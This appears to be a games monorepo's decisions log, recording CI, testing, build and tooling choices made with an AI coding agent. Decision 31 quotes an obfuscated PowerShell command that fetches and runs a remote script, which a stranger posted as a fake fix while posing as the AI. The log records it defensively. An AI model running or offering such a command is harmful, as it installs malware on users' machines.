# Decisions

What was decided for the whole repository, and why. One entry each, newest last; a game's own decisions live in its
`CLAUDE.md`. When a decision is reversed, strike it through and add the new one below; don't delete it.

The evidence behind the first entries is the audit of 6 Nov 2026 of Tethys, Rootshock, Overworld and Planet-Viewer,
which found four repositories sharing no code, copying it instead (the same random number generator four times, one
`publish.sh` three times), on three incompatible stacks.

1. **One repository for everything** (6 Nov 2026). Games, labs and shared packages live together. The shared code is
   small (about 1k lines when first counted) and a separately versioned package would cost a release and a bump pull
   request for every change to it; here an engine change and the games using it are one pull request, CI builds every
   game on every change, and every session can see everything that already exists, which is what stops systems being
   rebuilt. Cost: one site for all, so older games' own addresses change when they move in.
2. **Build for the future with structure, not features** (6 Nov 2026, the person). Ahead of need: places (`games/`,
   `labs/`, `packages/`), rules (promotion, architecture), tests and a record (`CATALOG.md`, this file). Not ahead of
   need: any system. Animation, procedural music, texture and mesh generators, multiplayer and the like each get built
   when a project wants them, in a lab first, and promoted when a second project does.
3. **Labs live here** (6 Nov 2026, the person). Every game so far began as a one-shot to try a model, so one-shots get a
   first-class home with one rule: they build.
4. **TypeScript, strict; Vite; Vitest; npm workspaces** (6 Nov 2026, the person: all future games in TypeScript). Types
   catch the mistakes a codebase written by a model and reviewed by a person keeps making; Vite builds and serves;
   npm workspaces need nothing beyond Node, and let a lab pin a different three.js than a game. Settings from
   Rootshock's `tsconfig.json`. The repository's own tools are TypeScript run directly by Node (22.18 or later), with no
   build step.
5. **The sim never touches the renderer or the page** (6 Nov 2026). Rootshock's rule (its `docs/engine.md` §3), made the
   rule for every game and enforced by a test in each. With plain-data state and seeded randomness it keeps headless
   tests, saves, a server, multiplayer and a new renderer possible without a rewrite.
6. **Recipes, not cakes** (6 Nov 2026). All three games were found entirely procedural: no asset was loaded anywhere.
   Generators and their parameters go in git; outputs are made at build or run time. Keeps the repository small and
   out of Git LFS, and one recipe serves every resolution.
7. **No general physics library by default** (6 Nov 2026). None of the games uses one. Rootshock decided against Rapier
   in writing (`docs/engine.md` §2 and §6: a 3.1 MB WebAssembly module against a 0.87 MB game, an asynchronous start, a
   second world to keep in step, and state that cannot be saved as plain data); Tethys has its own contact code. A game
   that wants one adds it as that game's dependency; it becomes a package by the promotion rule like anything else.
8. **Pull request previews by `.github/publish.sh`** (6 Nov 2026, the person: whatever is easier and brings up the
   preview). The script three of the repositories already used, writing `gh-pages` with no third-party action holding
   write access, and commenting the preview's link on the pull request. Its kept copy per version is dropped: with every
   game on one site a full copy per merge would outgrow Pages, and the `gh-pages` history keeps every version anyway.
9. **A fresh branch per change, or per prompt** (6 Nov 2026, the person). Planet-Viewer's rule, so one pull request can be
   merged while the next is under way.
10. **`CLAUDE.md` is the rulebook; `AGENTS.md` points to it** (6 Nov 2026). The standard requires the branch, pull request
    and identity rules to be stated in `CLAUDE.md`; other agents read `AGENTS.md`, which sends them there.
11. **The trends report is run by hand** (6 Nov 2026, the person), not on a schedule.
12. **What `@wb/core` took first, and what waited** (6 Nov 2026, Phase 4). From the audit's list of systems found in two
    or more games, `@wb/core` took the ones that can move without changing what any game does:
    - the random number generator: the same algorithm, giving the same numbers, in all four repositories (pinned by
      `packages/core/test/golden.test.ts`);
    - the fixed-step loop and the frame meter, both from Rootshock and now also in the game template;
    - the angle and interpolation maths.

    Waiting, each for a reason:
    - **save storage**: every game's saves hold players' data in its own format, and moving them onto one store changes
      how each saves, for nothing a player would see;
    - **the WebAudio core**: it would change how two games sound, and a session cannot hear;
    - **input** (pointer lock with a drag fallback, the touch stick): Tethys's input is wired into its game, and a rewrite
      changes its feel;
    - **noise**: Tethys's value noise and Overworld's Perlin noise are different algorithms, each bound to its worlds;
    - **collision**: the two 3D games share ideas (verlet constraints, closest points), not code.

    Each is promoted when a game needs it and the person can check the result: they hear the sound, or play the feel.
    `docs/audit-2026-11.md` keeps the audit's detail for each, so its session starts from it.
    Rootshock's resolution governor stays in Rootshock, its only user.
13. **A dev mode in every new game** (6 Nov 2026, from the person's "god mode without needing to ask"). Under `?dev` the
    template has a frame readout (`Meter`), the state on `window.game`, and P pause, `.` step, T slow time; each game adds
    its own keys to `DEV_KEYS`. What the two 3D games' dev modes shared was this pattern (Rootshock: a key map and T for
    slow time; Tethys: console helpers and a readout); their actual keys (fly, god, teleport) are each game's own.
14. **A game with no build step takes `@wb/core` as a committed file** (6 Nov 2026, Overworld). TypeScript games import
    the package's source; a game that is served as it is (Overworld) or built by its own script (Tethys) gets
    `packages/core`'s build copied into its `vendor/` and committed, so the folder still runs as it always did, with
    nothing to build first. Its `npm test` fails when the copy is stale. A generated file in git is the exception to the
    rule, and this is what it buys.
15. **Browser tests are a workspace's `smoke` script** (6 Nov 2026). `test` stays headless and fast; `smoke` needs
    Chromium and runs in CI after it is installed (`node tools/each.ts smoke`). Overworld's play-save-reload test is the
    first.
16. **The games that moved in keep their own architecture: grandfathered** (6 Nov 2026; the word the person's, 7 Nov:
    "these games were built before the architecture was fully created and so they are grandfathered in"). Rootshock is TypeScript with its own layer rule
    (close to this repository's); Overworld is plain JavaScript modules served as they are; Tethys is JavaScript in one
    shared scope, built by its own `build.js` and `build.py`. The architecture rules in `CLAUDE.md` are for games started
    here. Bringing an older game to them (TypeScript, the sim/present split) is a project of its own and the person's call;
    until then each game's `CLAUDE.md` says how it is built. Each takes from `@wb/core` what it can without changing what it
    does: Rootshock all of it, Overworld and Tethys the random numbers (and Tethys the string hash).
17. **A pull request runs the tests of what it changed** (7 Nov 2026, the person). Tethys's suite takes about 15 minutes,
    and every pull request was running it, a one-line Rootshock change included. Now a pull request's tests and browser
    tests are those of the workspaces it changed and of every workspace that uses one of them, by the `@wb/*`
    dependencies the catalog shows (`tools/lib/affected.ts`, pinned by `tools/test/affected.test.ts`). A change outside
    any workspace (the tools, the workflows, the lockfile, root config) runs everything; documentation and Claude's own
    settings run none. Types, the catalog, the builds and the boot check still cover everything, being quick. A push to
    `main` always runs everything, so a gap in the choice would still show there, after the merge.
18. **CI tries the templates** (7 Nov 2026, the person). Nothing built or tested `tools/templates/`, so a template
    broken by a change to the tools or to `@wb/core` would only show when someone next ran `npm run new`.
    `tools/try-templates.ts` scaffolds a game and a lab in a throwaway copy of the repository and installs, typechecks,
    tests, builds and boots them (about 15 s). On a pull request it runs when the tools, root config or a package
    changed; on `main`, always.
19. **The tools run on Windows too** (7 Nov 2026, the person). The person's own machine is Windows, where
    `spawnSync('npm', …)` fails (npm is a `.cmd`, which Node will not start without a shell) and a path made from
    `new URL(…).pathname` reads `/C:/…`. Every tool now starts npm through `tools/lib/npm.ts` (npm's own script with this
    Node when npm started the tool, else `npm`, through a shell on Windows only; `tools/test/npm.test.ts` pins the
    Windows branch, which no session can run) and makes paths with `fileURLToPath`. New tools should do the same.
20. **CI is one job per workspace, side by side** (7 Nov 2026, the person: "what is smartest long term"). A plan job
    (`tools/plan.ts`) lists the workspaces whose tests have to run, the same choice as `--changed` (decision 17), and
    each gets a job of its own; a shared job runs the quick whole-repository checks; an `all` job passes only if every
    one did. Main now takes as long as its slowest workspace (Tethys, about 17 minutes) rather than every workspace in a
    row, and it stays that way as games are added. A pull request's checks name the game that failed, and Tethys's
    timing-sensitive tests no longer share a machine with Rootshock's. Public repositories pay nothing for the minutes.
21. **The index's pictures are taken from each build, as the site is published** (7 Nov 2026, the person: "live
    screenshots from CI, not hand-made art"). `tools/cards.ts`, in `pages.yml`, opens each game's and lab's build in
    headless Chromium as its `package.json`'s `card` says (the address, the window, what to click and wait for) and
    writes the small WebP pictures the index shows; none is committed, the build and the card setting being the recipe.
    Under software WebGL a heavy game queues frames faster than they are drawn, and a screenshot waited behind all of
    them (Rootshock and Tethys in CI: 20 s and no picture). `tools/lib/browser.ts` now holds a game to one frame at a time
    (a one-pixel read after each: `gl.finish()` does not wait in Chromium) and stops its loop before the picture, about
    30 s for each of the two; `tools/look.ts` does the same, so the boot check's screenshots of them work too. So the
    per-game settings are about what the picture shows, not whether one can be taken: Rootshock's asks for
    `?shot=lobby` (its title shows the lobby or the cargo bay at random), Planet-Viewer's presses Generate and pictures
    the map (since 8 Nov 2026 the globe, through its `?card`: the person asked for "the 3d planet"). When the pictures fail the site is still published, each card showing its name.
22. **The site's index is a dark gallery** (7 Nov 2026, the person: "I'd go with the dark gallery, though it does look
    like it could use some love. I'd have it run as a dark page by default"). Three designs were built from the real
    games and compared on pull request 14's preview: a field journal, a quiet dark gallery, and a newspaper front page
    (Claude's pick, for leading with what changed). The gallery is `tools/site/gallery.ts`: each game and lab hangs as
    its picture with a small wall label; the most recently changed game is featured (on a preview, what the pull
    request changed) and the rest keep the catalog's order; the labs are smaller studies. It is dark whatever the
    system's setting; "Lights on" gives a light page, remembered in that browser, and without script the page is simply
    dark. The other two designs are in that pull request's history (commit 5fee142), not in the tools.
23. **Each workspace's job builds and boots it; the shared job is only the quick checks** (7 Nov 2026, the person). The
    shared job took 8.5 minutes, 7.5 of them booting the four games in one browser: closing a page waits for a renderer
    stuck in long software-WebGL frames, and the next page queued behind it (Tethys 5 min, Planet-Viewer 1.7 after it).
    `tools/look.ts` now gives each target a browser of its own and closes it whole, and takes no screenshot with
    `--no-shot` (CI: nobody looks at it). Building and booting moved into each workspace's job, so a pull request boots
    only what it affects; the shared job keeps types, the tools' tests and the catalog, and installs Chromium only when the
    plan says the templates must be tried.
24. **Tethys's suite runs side by side on its one machine~~, not split across jobs~~** (7 Nov 2026; the person asked for it in
    a few minutes, nothing checked less, and left the way to Claude). It was 19 runs one after another, 18 minutes in CI.
    Profiled first, two causes went (Tethys v11.93.3, the results the same to the bit): the ecology model's lookups by
    name, two thirds of census.js and live.js, and the test stub's scene, which gained a copy of the sky every frame.
    Then `node build.js --test` runs side by side: the four runs that assert on a time they measure first, alone; the
    rest on the machine's cores. CI's test step went to 6–8 minutes, by the runner (4.5 on a 4-core session). ~~Splitting a game's suite across CI
    jobs (a `shards` list in its package.json that `tools/plan.ts` turns into `tethys-1`, `tethys-2`…) was weighed and
    not built: side by side speeds up the person's machine and every session's `npm run check` as much as CI, shards
    only CI, for new machinery in the plan, the jobs and the matrix.~~ CI's 4 processors behave like 2 cores (alone, a run
    takes the same time there as on a session; side by side, about 1.5 times as long), so CI is the one place more
    machines would still help: down to about 3.5 minutes, smoke.js alone being the floor. ~~That is the person's call.~~
    Split since (25).
25. **A suite too slow for one machine is split across CI jobs** (8 Nov 2026; the person, on 24: "If you think splitting
    it would work, and improve performance without causing a huge headache, then go for it"). A workspace's package.json
    `"shards": n` makes `tools/lib/jobs.ts` give its tests n jobs, `<name>-1` … `<name>-n`, each run with `SHARD=k/n`, and
    its build, browser tests and boot one more job named for it. The workspace's test script runs its k-th part: Tethys's
    build.js and build.py deal their runs longest first, by each run's measured seconds, to the part with the fewest so
    far, and each part runs its own timed runs first and alone (24). Tethys has three (its CHANGELOG, v11.93.4, has the parts and their times). Side by side (24)
    stays: it is what a session and the person's machine run, and what each part runs on its machine. The cost is the
    seconds beside each run in build.js and build.py, to keep roughly right as tests grow; a stale number only
    unbalances the parts, it never drops a run.
26. **Every change says what it cost** (14 Nov 2026; the person: "I typically play the previews, feel it laggier and decide
    to wait until I'm done with the current thing before doing the performance pass. Is there any way to tell the next model
    this stuff?"). Lag felt in a preview was put off to a pass at the end of a run of work, by which time several versions
    had added to it and nobody knew which (Tethys's `sample()` doubled over ten believability steps, v11.137–147, unmeasured).
    Now a pull request that touches anything run every frame or at load measures it before and after with the game's own
    tools and puts the numbers in its description and its CHANGELOG entry, a step worse by more than 10% in its first line
    with why it is worth it; what a session cannot measure (the GPU) it says it did not. The person's preview is the check of
    the feel, the numbers of the cost. The checklist is the `perf` skill; Tethys's tools and what to run for what are its
    CLAUDE.md, "Performance". Timings are not in CI (on shared runners they are noise); the suite holds the deterministic
    proxies instead (the shape checks, the tape's replay).
27. **The site's writers run side by side, one per slot** (16 Nov 2026; the person, after merging Tethys's v11.155–157 at
    once: "would you mind making the PR not red and merge correctly?"). pages.yml had one concurrency group for every
    run, and GitHub keeps one run waiting in a group: a merge's push and its pull requests' close events, arriving within
    seconds, cancelled each other — two close runs that day (red on the merged pull requests), and ~40 closed pull
    requests' previews (28–88) never removed, cleared by hand the same day. Now each slot — the live site, each pull
    request's preview — has its own group, so a slot's own runs queue and no other slot's can cancel them; and
    publish.sh, which only ever replaces its own slot, starts its write over from the new gh-pages when another slot's
    push beat it (never forced; up to five tries). Dry-run with four slots pushing at once to a scratch remote: every
    write landed.
28. **What a frame asks of the GPU is counted, and Tethys's counts are held in CI** (18 Nov 2026; the person, on whether
    anything beat screenshots for performance: "Do 1 and 2 first" — one command for the perf skill, and the GPU's work
    counted). Decision 26 left the GPU's side unsaid ("nothing here can"), and the node benches run against a stand-in for
    three.js, so draws, uploads and three's own submission were never measured — yet the draw count was once most of
    Tethys's frame (v11.52). Headless Chromium cannot time a GPU, but it can count what the page asks of one: draws,
    instances, triangles, program changes, uniforms, passes, bytes sent and copied, readbacks, compiles
    (`tools/lib/browser.ts` `glCounting`; `look --gl` for any game). With the page on a clock of its own and `Math.random`
    seeded the counts are exact and the same on any machine, so unlike a time they can be held in CI: Tethys's
    `test/gpu.js --check` (its `npm run smoke`) fails when a count at one of four places moves more than 10% either way from
    `test/gpu.json`, and a change that means it commits the new file, so the diff shows the move. Falls fail too, so the
    file stays the truth and a later rise is measured from it. Still unmeasured, and said so: what a shader costs per vertex
    and per pixel. The other half of the same answer is one command: Tethys's `node test/perf.js` reads what the branch changed, runs
    the benches those files call for against the merge base's sources, and prints the pull request's table.
29. **The GPU's time is taken as a proxy, by what is drawn, and a change says whether the picture moved** (19 Nov 2026; the
    person, asking for Tethys's performance pass: "Are there any performance concerns that could be fixed with better
    architecture, process or setup on your end? I am very open to improving your ability to workflow."). Decision 28 counted
    what a frame asks of the GPU and left what it spends unmeasured. Headless Chromium draws with SwiftShader, a CPU running
    the shaders: slow, and its ratios are not a real GPU's, but a draw timed alone on it (a one-pixel read before and after)
    is a time per thing drawn, and the same frame drawn at a tenth of each side splits it into vertices and pixels. Tethys's
    `test/fill.js` does that at the benches' places, names each draw (a flora species, the terrain, the sky, a pass), and reads
    the picture whole, so two trees compare pixel for pixel; `test/perf.js --only fill` puts it in the pull request's table.
    Its first use found two thirds of the flora's vertex work thrown away and the sky shaded under water behind the surface
    (v11.187). It is a time on a shared machine, so never held in CI; the person's readout stays the measure.

30. **Browser tests too slow for one machine are split across several, as a suite's tests are** (27 Nov 2026; the person,
    after a Tethys pull request went red: *"is there some way we can speed up these like, timing out checks, it sucks to wait
    for 30 minutes for some random thing"*). Tethys's job named for it ran its browser tests one after another — `test/gpu.js
    --check` at seven places 20.5 minutes, the rest 10 — 31 to 36 minutes against its 45-minute limit, so a slow runner
    cancelled a good pull request (#218, green on its re-run). A workspace's `"smokeShards": n` (tools/lib/jobs.ts) now makes
    `<name>-browser-1` … `-n`, each building and running `npm run smoke` with `SHARD=k/n`, and the job named for it keeps the
    build and the boot. Tethys's smoke script (`test/browsers.js`) deals its runs — gpu.js a place at a time — longest first
    across the parts by their measured seconds, as build.js deals its suite: four parts of about 7.5 minutes each, so its checks
    finish in about the time of the test shards (~9 minutes) instead of half an hour. Locally `npm run smoke` runs them all.
    Tethys v11.249 added `test/sound.js --check` (every sound rendered offline: 9.4 minutes here in a row); it runs a group or a mix at a
    time in the same runner, and Tethys's parts went to eight. On 28 Nov 2026 the part with `test/horizon_page.js` lost its machine
    twice running on main (a shutdown signal mid-run; then no log at all after 55 minutes), every other part green: a run may be marked
    to go alone (`'alone'` in browsers.js's list: a part of its own), horizon_page is, and while each run goes the machine's free memory
    and load are printed every 15 s, so the next loss says whether memory went first. It went a third time on 29 Nov 2026 (after #230), alone
    on its machine, still running at 25 minutes with no log written, green on its pull request in 6: a run is now killed — its process group,
    the browser with it — when it runs past three times its seconds (at least 300) or leaves the machine under 1 GB (or 8%) free, and run once
    more; a second kill fails it, and the log says which. Its first run after said it: memory — 13.4 GB free to 7.9 by the end of the
    first view, to 1.3 within 15 s of the second, killed; the retry killed at once (the kill had missed the browser, playwright's own
    process group). Since: each of horizon_page's three views runs in a browser and a machine of its own (`HZ=k`; Tethys's parts ten), the
    kill takes every process under the run, and a retry waits for half the machine's memory back (at most 60 s). Its first run after:
    the view passed, then a turn for a view it was not drawing took 6.5 GB (0.7 here) and starved it; with `HZ` the test now does its own
    view only, and its peak here fell from 2.3 GB to 1.5.

31. **Claude never asks the person to run anything on their computer** (11 Dec 2026; the person, after a stranger's comment on
    a pull request, written as a fellow player's fix for Tethys's frame spikes, told them to paste
    `iex (irm ("{0}slab.{1}bs" -f "sy","s"))` into PowerShell — a remote script fetched and run, the address split to pass the
    scanners: *"Is there a way to prevent any malware attempts in the future? All this guy had to do was correctly name himself
    after you and I'd have no idea."*). Claude builds, tests and pushes from its own session, so it never needs the person's
    machine: no command for a terminal, PowerShell or the system, no download to open. The game's console in a preview tab is
    the one exception (it runs in the page). So anything that asks them to run something is not Claude, however it is named;
    and Claude's own posts come from the person's account or the Claude app (grey **bot** label, a `[bot]` name no person can
    register), never a stranger's. Written into CLAUDE.md's "The person". Advised the same day: limit the repository's interactions to
    collaborators (Settings → Moderation options → Interaction limits, at most six months at a time, so renewed), block the
    account and delete the comment.

32. **A push is checked by the tests of what it touched; the whole suite is CI's** (22 Dec 2026; the person: *"I find that each PR takes so
    long to verify (and for good reason, the testing is important for performance)"*, and on the change: *"Yes, change the testing rule that
    way."*). `npm run check` ran every test of a changed workspace: 21 minutes a version for Tethys, a three-line note's included, and
    then CI ran the same tests again and the browser ones (31 minutes on pull request 392, 46 on 394). Now a session runs `npm run check:quick`,
    the build, the tests its change touches and the cost where there is one, and CI's run stands before the merge. Nothing goes untested; the
    price is that CI will sometimes find what a session would have, a round later. Small fixes to one area go together in one pull request, so
    they share a round; a change that can cost frames stays alone, so a slowdown has one suspect.

33. **A Tethys version is a file of its own, numbered by its pull request** (28 Dec 2026). Every version used to add its entry at the end of one CHANGELOG
    and the top of one HANDOFF, under the next number, so of two pull requests open at once the second always conflicted: v11.402 was three
    pull requests' number on the same day, and two were numbered again by hand. The person was offered *"giving each PR its own small changelog file and assigning the
    version number at merge"*, and said go ahead. The number is not assigned at the merge after all: `main` takes nothing but the person's merges, so nothing could
    write it there. The pull request's own number does the same job, being unique from the moment it opens. So versions jump from v11.40x to v11.43x, and have gaps.

34. **A newer push stops the checks it replaces, and the browser tests are dealt by what they take now** (31 Dec 2026; the person: *"I am merging the
    minute I can, these checks take ages. It takes me 45 minutes on Github to merge fully."*). A pull request alone took 25 to 37 minutes; six at once,
    with a full run on `main` for every merge, shared GitHub's 20 machines and took up to 72. Two causes. `check.yml` never stopped a run that a newer push had
    replaced: now there is one run for a pull request and one for `main`, whose newest run holds every merge before it (a merge's own run can show
    "cancelled" for that reason; the last one is the one to read). If that one fails after several merges, the merges since the last green are the suspects. And
    `test/browsers.js` dealt Tethys's browser tests by seconds measured on 26 Dec, before the reefs: one machine had 35 minutes, and three stood empty after 5,
    because each view of horizon_page had one to itself (30, above). With the seconds of four runs of 31 Dec, and those views going first on their machines
    instead of alone, the longest has 23: `test/depth_page.js` by itself, so the next gain is splitting that test and motion's `deck`, `body` and
    `ring`. Every test still runs. The seconds go stale as the world grows: measure them again when the longest part's log says it is well over.

35. **Work that waits in a line is joined and tested as one before it goes up** (1 Jan 2027). Pull requests go to the person one at a time, in the order of their
    numbers, and the next ones wait, finished, each cut from the one before it. Each can pass and the line still fail. Joined in one copy for the first time, the line of 1 January
    would not have loaded: every file of Tethys's `src/` shares one set of names, and the grazing used some that the new reefs and the weapons had too. And quills hung inside the basalt
    columns for three branches, because each had been tried with the tests picked for what it touched (32), and none had picked the one that asks where quills hang. So: before a merge order is given, everything in the
    line is merged into one copy, which must load as one; and the whole suite is run there once, in the session, while the line waits. A fault is put right on the
    branch it came from and carried up the line from there. 32 stands for one change by itself.

36. **A pull request that cannot touch the sky leaves out the three checks that fly through it** (2 Jan 2027; the person: *"I am always open to fewer PRs if possible as well. They take a long
    time to land on git and go through our checks. which is good but any shortening is appreciated"*, and on this: *"yes, skip the cloud checks unless the sky changes"*). In five runs of 1 and 2 January
    Tethys's longest job was always `test/motion.js` on high: `deck` (in the clouds, 22 to 33 minutes), then `ring` (over a wood from 300 m to 2 km, 14 to 29) and `body` (an animal before the clouds, 7 to 15). They look for
    flicker, blur and rings of detail, on machines with no graphics card, and ran for a new eel too. Now they are a group, `sky`, in Tethys's package.json (`"smokeGroups"`), with the files it watches:
    the sky, the clouds, the far land, the woods, the ground near and far, the frame itself. `tools/plan.ts` leaves a group out of a pull request that changes none of its files, and its log says so; a change
    shared by every workspace, or to a package the game uses, runs everything, and so does every merge to `main`. Of the last 32 pull requests 11 would have left them out, every one that was about animals only. **The price:** if something else
    breaks the sky, `main` says it after the merge and not before. So Claude reads `main`'s run after merging a pull request that left them out. Their shorter kin stay on every pull request: the same flights on
    low, and the horizon, the bars and the rise on high.
    The same day the rest was dealt again: `test/depth_page.js` in three runs (it was one of 17 to 24 minutes), `test/smoke.js` on high in three (14 to 18), the tests on five machines where they had three and the browser tests on
    twelve where they had ten, by the seconds of those five runs (`games/tethys/test/seconds.json`). With the two small jobs and the preview that is GitHub's twenty machines, so one pull request at a time has them all.
    The line of 35 is one pull request now, so its own checks are the whole suite on everything joined: a session need not run it a second time.
